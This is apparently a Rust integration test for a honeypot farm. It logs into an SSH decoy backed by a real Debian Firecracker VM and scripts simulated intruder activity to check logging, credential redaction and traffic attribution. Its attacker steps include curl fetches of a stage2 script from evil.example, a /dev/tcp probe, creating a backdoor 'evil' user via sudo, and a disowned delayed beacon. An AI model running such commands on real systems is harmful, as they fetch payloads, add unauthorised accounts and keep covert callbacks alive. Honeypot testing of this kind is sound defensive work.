//! End to end: a login on the ssh decoy ends in a real Debian in a real Firecracker machine, in
//! a network slot of `deploy/twinhost`, with the farm's own fake internet behind it.
//!
//! Skipped unless `RSH_FARM_FC` names a directory made by `twins/debian/build.sh`, and either
//!
//! * `RSH_FARM_FC_AGENT` is the socket of a running `rsh-twin-agent` (the farm needs no
//!   privilege: run the test as the user the agent answers), or
//! * `RSH_FARM_FC_SLOTS` is a file with the output of `deploy/twinhost/twin-net.sh slots`, and
//!   the test runs as root: the farm runs the driver itself.
//!
//! The slots must be up, and nothing else on their fake internet's ports. `lab/kvm/README.md`
//! has a machine for it.

use std::path::{Path, PathBuf};

use rsh_core::Timestamp;
use rsh_core::fleet::{Approval, ApprovalScope, EgressMode};

use super::*;

/// Where the driver makes its jails when the farm runs it.
const JAILS: &str = "/var/tmp/rsh-farm-fc/jail";

struct Machine {
    image: PathBuf,
    driver: serde_json::Value,
    /// The farm runs the driver: what it leaves can be looked at.
    own_driver: bool,
}

fn yaml(path: &Path) -> serde_json::Value {
    let text = std::fs::read_to_string(path).unwrap_or_else(|e| panic!("{}: {e}", path.display()));
    serde_yaml_ng::from_str(&text).unwrap_or_else(|e| panic!("{}: {e}", path.display()))
}

fn machine() -> Option<Machine> {
    let image = PathBuf::from(std::env::var_os("RSH_FARM_FC")?);
    if let Some(socket) = std::env::var_os("RSH_FARM_FC_AGENT") {
        let socket = PathBuf::from(socket);
        return Some(Machine {
            image,
            driver: serde_json::json!({ "kind": "agent", "config": { "socket": socket } }),
            own_driver: false,
        });
    }
    let slots = PathBuf::from(std::env::var_os("RSH_FARM_FC_SLOTS")?);
    Some(Machine {
        image,
        driver: serde_json::json!({ "kind": "firecracker", "config": {
            "firecracker_binary": "/usr/local/bin/firecracker",
            "runtime_dir": "/run/rsh-farm-fc",
            "enable_pci": true,
            "slots": yaml(&slots)["slots"],
            "jailer": {
                "jailer_binary": "/usr/local/bin/jailer",
                "chroot_base_dir": JAILS,
                "uid": 65010,
                "gid": 65010,
            },
        }}),
        own_driver: true,
    })
}

/// The farm's parts for the image: its kind as the build wrote it, and the pool, the decoy and
/// the fake internet that go with it.
fn parts(machine: &Machine) -> Parts {
    let kinds = yaml(&machine.image.join("kind.yaml"));
    let kind = kinds[0]["spec"]["kind"]
        .as_str()
        .expect("the kind's name")
        .to_owned();
    let mut pool = pool_spec();
    pool.name = kind.clone();
    // The kind's own limits hold: none is lowered.
    pool.limits = serde_json::from_value(serde_json::json!({
        "vcpus": 0, "memory_mib": 0, "disk_mib": 0, "bandwidth_kbps": 0,
    }))
    .expect("limits");
    pool.max_size = 2;
    let section = serde_json::from_value(serde_json::json!({
        "driver": machine.driver,
        "identities": { kind.clone(): { "image": pool.image, "image_sha256": pool.image_sha256 } },
        "pool": {
            "kinds": kinds,
            "max_total_twins": 2,
            "probe_max_age_ms": 30_000,
            "probe_timeout_ms": 1_000,
            "allow_without_probes": false,
            "destroy_attempts": 3,
            "timeouts": { "ready_ms": 120_000 },
        },
        "node_rules": [{
            "name": "lab-grant",
            "effect": "grant",
            "when": { "exposure_class_in": ["lab"] },
        }],
        "maintain_interval_ms": 200,
    }))
    .unwrap_or_else(|e| panic!("twins: {e}"));
    let mut net = fakenet(None);
    let mut config = serde_json::to_value(&net.config).expect("fakenet");
    let listen = yaml(&crate_dir().join("../../deploy/twinhost/fakenet-listen.yaml"));
    config["listen"] = listen["listen"].clone();
    net.config = serde_json::from_value(config).unwrap_or_else(|e| panic!("fakenet: {e}"));
    Parts {
        section,
        fakenet: Some(net),
        pool,
        decoy: Box::new(move |f| {
            let mut d = twin_decoy(f);
            d.twin_policy.pool = Some(kind.clone());
            d.egress.mode = EgressMode::FakeInternet;
            // Loosened egress needs two approvers of its own.
            d.approvals = ["first", "second"]
                .map(|who| Approval {
                    approver: who.into(),
                    scope: ApprovalScope::Egress,
                    at: Timestamp::now(&SystemEnv::new()),
                    comment: None,
                })
                .to_vec();
            d
        }),
    }
}

async fn typed(channel: &mut Channel<Msg>, run: &mut Run, line: &str, until: &str) {
    run.stdout.clear();
    channel.data_bytes(line.as_bytes().to_vec()).await.unwrap();
    channel.data_bytes(&b"\r"[..]).await.unwrap();
    read_until(channel, run, until).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_login_ends_in_a_real_debian() {
    let Some(machine) = machine() else {
        eprintln!(
            "skipped: RSH_FARM_FC with RSH_FARM_FC_AGENT or RSH_FARM_FC_SLOTS is not set \
             (needs KVM)"
        );
        return;
    };
    // What the farm says, for a run that goes wrong.
    let _ = tracing_subscriber::fmt()
        .with_env_filter(tracing_subscriber::EnvFilter::from_default_env())
        .with_writer(std::io::stderr)
        .try_init();
    let start = Instant::now();
    let since = |what: &str| eprintln!("{:6.1} s  {what}", start.elapsed().as_secs_f32());
    let (mut farm, dir) = farm_of(parts(&machine), Setup::default()).await;
    since("farm up");
    let report = farm.node().report().expect("a desired state");
    assert_eq!(report.added.len(), 1, "{report:?}");
    let manager = farm.node().twins().cloned().unwrap();
    until_within("a warm machine", Duration::from_secs(150), || {
        manager.metrics().kinds.values().any(|k| k.warm > 0)
    })
    .await;
    since("a machine is warm");

    // One connection leaves a script behind.
    let ssh = login(&farm).await;
    since("logged in");
    let run = exec(&ssh, "id; hostname; uname -sr; cat /etc/debian_version").await;
    since("first command answered");
    eprintln!("{}", run.out());
    assert_eq!(run.status, Some(0), "{run:?}");
    assert!(run.out().starts_with("uid=1000(admin)"), "{run:?}");
    assert!(run.out().contains("Linux 6."), "{run:?}");
    assert!(run.out().contains("\n13."), "{run:?}");
    let run = exec(
        &ssh,
        "printf '#!/bin/sh\\necho ran-$((6*7)) as $(id -un)\\n' > stage.sh && chmod 700 stage.sh",
    )
    .await;
    assert_eq!(run.status, Some(0), "{run:?}");
    drop(ssh);

    // The next finds it: an actor has one machine.
    let ssh = login(&farm).await;
    let run = exec(&ssh, "./stage.sh").await;
    assert_eq!(run.out(), "ran-42 as admin\n", "{run:?}");
    since("second connection answered");

    // What the emulator could only pretend: a second account, usable at once.
    let run = exec(
        &ssh,
        "echo correct-horse | sudo -S -p '' sh -c 'useradd -m evil && echo evil:x1 | chpasswd' \
         && echo x1 | su evil -c id",
    )
    .await;
    assert!(run.out().contains("(evil)"), "{run:?}");

    // Nothing in the guest names the platform.
    let run = exec(
        &ssh,
        "cat /proc/cmdline; env; ls -a / /run; hostnamectl; \
         echo correct-horse | sudo -S -p '' dmesg; \
         grep -ril rshoney /etc /opt /usr/local /home 2>/dev/null; true",
    )
    .await;
    let seen = run.out().to_lowercase();
    for word in [
        "rshoney",
        "honey",
        "rsh-",
        "rshtw",
        "farm",
        "decoy",
        "firecracker",
    ] {
        assert!(!seen.contains(word), "{word}: {seen}");
    }

    // A download goes to the fake internet, whatever the address, and nowhere else.
    let run = exec(
        &ssh,
        "getent ahostsv4 evil.example | head -1; \
         curl -s -m 10 -o /dev/null -w '%{http_code}\\n' http://evil.example/stage2.sh; \
         curl -s -m 10 -o /dev/null -w '%{http_code}\\n' http://203.0.113.9/x; \
         ping -c1 -W2 1.1.1.1 >/dev/null 2>&1 && echo LEAK; \
         timeout 3 bash -c 'exec 3<>/dev/tcp/10.99.0.1/22; head -c 7 <&3' 2>/dev/null; true",
    )
    .await;
    eprintln!("{}", run.out());
    let lines: Vec<String> = run.out().lines().map(str::to_owned).collect();
    assert!(
        lines.len() >= 3 && lines[1] != "000" && lines[2] != "000",
        "{run:?}"
    );
    assert!(
        !run.out().contains("LEAK") && !run.out().contains("SSH-2.0"),
        "{run:?}"
    );
    since("downloads answered");

    // A terminal, with history and completion of a real bash.
    let mut channel = ssh.channel_open_session().await.unwrap();
    channel
        .request_pty(true, "xterm-256color", 120, 40, 0, 0, &[])
        .await
        .unwrap();
    channel.request_shell(true).await.unwrap();
    let mut run = Run::default();
    read_until(&mut channel, &mut run, "$ ").await;
    typed(&mut channel, &mut run, "cat /etc/hostn\t", "jump-01").await;
    typed(&mut channel, &mut run, "sudo -k id", "password").await;
    typed(&mut channel, &mut run, "correct-horse", "uid=0(root)").await;
    typed(
        &mut channel,
        &mut run,
        "systemctl is-system-running",
        "running",
    )
    .await;
    // Passwords no prompt announces: only the missing echo says what they are.
    let asks = [
        ("read -s PW; echo got-${#PW}", "hunter2-read"),
        (
            "stty -echo; read PW; stty echo; echo got-${#PW}",
            "hunter2-stty",
        ),
    ];
    for (ask, answer) in asks {
        typed(&mut channel, &mut run, ask, "got-${#PW}").await;
        tokio::time::sleep(Duration::from_millis(500)).await;
        typed(&mut channel, &mut run, answer, "got-12").await;
    }
    // Two in a row, typed key by key with nothing drawn in between; and one that is corrected.
    let two = "read -s A; read -s B; echo $B; echo both-${#A}";
    typed(&mut channel, &mut run, two, "both-${#A}").await;
    tokio::time::sleep(Duration::from_millis(500)).await;
    for answer in ["hunter2-one\r", "hunter2-two\r"] {
        for key in answer.bytes() {
            channel.data_bytes(vec![key]).await.unwrap();
            // As fast as nobody types, but not one packet.
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        // Between the two, bash turns the echo on and off again.
        tokio::time::sleep(Duration::from_millis(300)).await;
    }
    read_until(&mut channel, &mut run, "both-11").await;
    let corrected = "read -s PW; echo is-${#PW}";
    typed(&mut channel, &mut run, corrected, "is-${#PW}").await;
    tokio::time::sleep(Duration::from_millis(500)).await;
    typed(&mut channel, &mut run, "wrong\x17hunter2-kept", "is-12").await;
    // A line recalled behind a prompt that has changed, sent with the one that changes it.
    typed(
        &mut channel,
        &mut run,
        "echo recalled-$((40+2))",
        "recalled-42",
    )
    .await;
    typed(
        &mut channel,
        &mut run,
        "cd /tmp\r\x1b[A\x1b[A",
        "recalled-42",
    )
    .await;
    // Something that goes on after the intruder has left.
    let late =
        "(sleep 4; curl -s -m 5 http://late.example/beacon) >/dev/null 2>&1 & disown; echo started";
    typed(&mut channel, &mut run, late, "\nstarted").await;
    tokio::time::sleep(Duration::from_millis(300)).await;
    channel.data_bytes(&b"exit\r"[..]).await.unwrap();
    let run = finish(channel, run).await;
    assert_eq!(run.status, Some(0), "{run:?}");
    drop(ssh);
    since("terminal closed");

    let http = |events: &[serde_json::Value], url: &str| {
        action(events, "twin-http-request")
            .into_iter()
            .find(|e| e.to_string().contains(url))
            .cloned()
    };
    let events = farm
        .wait_for("the machine's request after the intruder left", |v| {
            http(v, "late.example").is_some()
        })
        .await;
    since("the beacon was seen");
    farm.wait_summaries(2).await;
    // What was read, for a run that goes wrong.
    for e in &events {
        match str_at(e, "/event/dataset") {
            "rshoney.command" => eprintln!("command: {}", str_at(e, "/process/command_line")),
            "rshoney.credential" => eprintln!("credential: {}", e["rshoney"]["credential"]),
            _ => {}
        }
    }
    let sessions = opened(&events);
    assert_eq!(sessions.len(), 2, "{sessions:?}");
    assert_events_valid(&events);
    assert_password_only_in_credentials(&events);
    assert_eq!(twin_ids(&events).len(), 1, "one actor, one machine");
    assert_eq!(twin_events(&events, "attached").len(), 2);
    command(&events, "cat /etc/hostname");
    command(&events, "sudo -k id");
    command(&events, "systemctl is-system-running");
    // The password asked for by sudo is the account's own: kept out, and said to be.
    let sudo: Vec<_> = of_dataset(&events, "rshoney.credential")
        .into_iter()
        .filter(|c| c.pointer("/rshoney/credential/twin") == Some(&true.into()))
        .collect();
    assert!(
        sudo.iter()
            .any(|c| str_at(c, "/rshoney/credential/secret_redacted") == "account_password"),
        "{sudo:?}"
    );

    for (ask, answer) in asks {
        command(&events, ask);
        secret(&events, answer);
        for e in events.iter().filter(|e| e.to_string().contains(answer)) {
            assert_eq!(str_at(e, "/event/dataset"), "rshoney.credential", "{e}");
        }
    }

    command(&events, two);
    command(&events, corrected);
    for answer in ["hunter2-one", "hunter2-two", "hunter2-kept"] {
        secret(&events, answer);
    }
    // The second answer is in the output of the command that shows it, and in no command line.
    let lines: Vec<&str> = (events.iter())
        .map(|e| str_at(e, "/process/command_line"))
        .collect();
    assert!(!lines.iter().any(|l| l.contains("hunter2")), "{lines:?}");
    let recalled = lines.iter().filter(|l| **l == "echo recalled-$((40+2))");
    assert_eq!(recalled.count(), 2, "{lines:?}");
    command(&events, "cd /tmp");

    // Whose the traffic was.
    for url in ["evil.example/stage2.sh", "203.0.113.9"] {
        let e = http(&events, url).unwrap_or_else(|| panic!("no request for {url}"));
        assert_eq!(session_of(&e), sessions[1], "{e}");
    }
    let beacon = http(&events, "late.example").unwrap();
    assert_eq!(
        str_at(&beacon, "/rshoney/outbound/attribution"),
        "after_session",
        "{beacon}"
    );
    assert_eq!(
        str_at(&beacon, "/rshoney/outbound/last_session_id"),
        sessions[1]
    );

    farm.stop().await;
    since("farm stopped");
    drop(dir);
    for (kind, k) in manager.metrics().kinds {
        let left = k.preparing + k.warm + k.assigned + k.paused + k.destroying + k.zombie;
        assert_eq!(left, 0, "{kind}: {k:?}");
    }
    if machine.own_driver {
        let left: Vec<_> = std::fs::read_dir(Path::new(JAILS).join("firecracker"))
            .into_iter()
            .flatten()
            .flatten()
            .map(|e| e.path())
            .collect();
        assert!(left.is_empty(), "jails left: {left:?}");
    }
}
